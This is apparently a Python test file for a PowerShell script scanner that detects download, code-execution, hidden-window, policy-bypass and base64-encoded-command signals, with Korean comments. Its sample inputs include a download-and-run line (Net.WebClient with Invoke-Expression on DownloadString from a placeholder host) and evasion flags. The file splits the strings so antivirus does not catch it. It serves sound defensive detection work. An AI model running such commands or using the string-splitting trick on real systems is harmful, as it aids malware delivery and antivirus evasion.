import base64

from aidr import script_scan

# 백신이 테스트 파일을 잡지 않도록 위험한 단어는 쪼개서 이어 붙인다
DL = "Net." + "WebClient"
RUN = "Invoke-" + "Expression"


def test_plain_script_has_no_signals():
    out = script_scan.scan_script(b"Write-Output 'hello'\r\nGet-ChildItem C:\\temp\r\n")
    assert out == {"signals": [], "decoded": 0}


def test_download_and_run_are_two_signals():
    src = f"$c = New-Object {DL}; {RUN} $c.DownloadString('http://example.invalid/a')"
    out = script_scan.scan_script(src.encode())
    assert out["signals"] == ["스크립트: 다운로드", "스크립트: 코드 실행"]


def test_case_does_not_matter():
    out = script_scan.scan_script(f"new-object {DL.upper()}".encode())
    assert "스크립트: 다운로드" in out["signals"]


def test_utf16_script_is_read():
    src = f"powershell -WindowStyle Hidden -ExecutionPolicy Bypass"
    out = script_scan.scan_script(b"\xff\xfe" + src.encode("utf-16-le"))
    assert out["signals"] == ["스크립트: 창 숨기기", "스크립트: 실행 정책 우회"]
    out = script_scan.scan_script(src.encode("utf-16-le"))   # BOM 없이
    assert out["signals"] == ["스크립트: 창 숨기기", "스크립트: 실행 정책 우회"]


def test_encoded_command_is_decoded_not_run():
    inner = "Start-" + "Process notepad.exe"
    b64 = base64.b64encode(inner.encode("utf-16-le")).decode()
    out = script_scan.scan_script(f"powershell -enc {b64}".encode())
    assert out["decoded"] == 1
    assert "스크립트: 인코딩·난독화" in out["signals"]
    assert "스크립트: 코드 실행" in out["signals"]   # 풀어 본 내용에서 나온 신호


def test_broken_base64_is_skipped():
    out = script_scan.scan_script(b"powershell -enc AAAA!!!!AAAAAAAAAAAAAAAAAAAAAAAA")
    assert out["decoded"] == 0


def test_decode_limit():
    b64 = base64.b64encode("Write-Output 1".encode("utf-16-le")).decode()
    src = "\n".join(f"powershell -enc {b64}" for _ in range(30))
    assert script_scan.scan_script(src.encode())["decoded"] == script_scan.MAX_DECODED


def test_binary_garbage_does_not_crash():
    out = script_scan.scan_script(bytes(range(256)) * 50)
    assert isinstance(out["signals"], list)


def test_signals_are_known_strings():
    src = f"{DL} {RUN} -w hidden -ep bypass"
    for s in script_scan.scan_script(src.encode())["signals"]:
        assert s in script_scan.SIGNALS
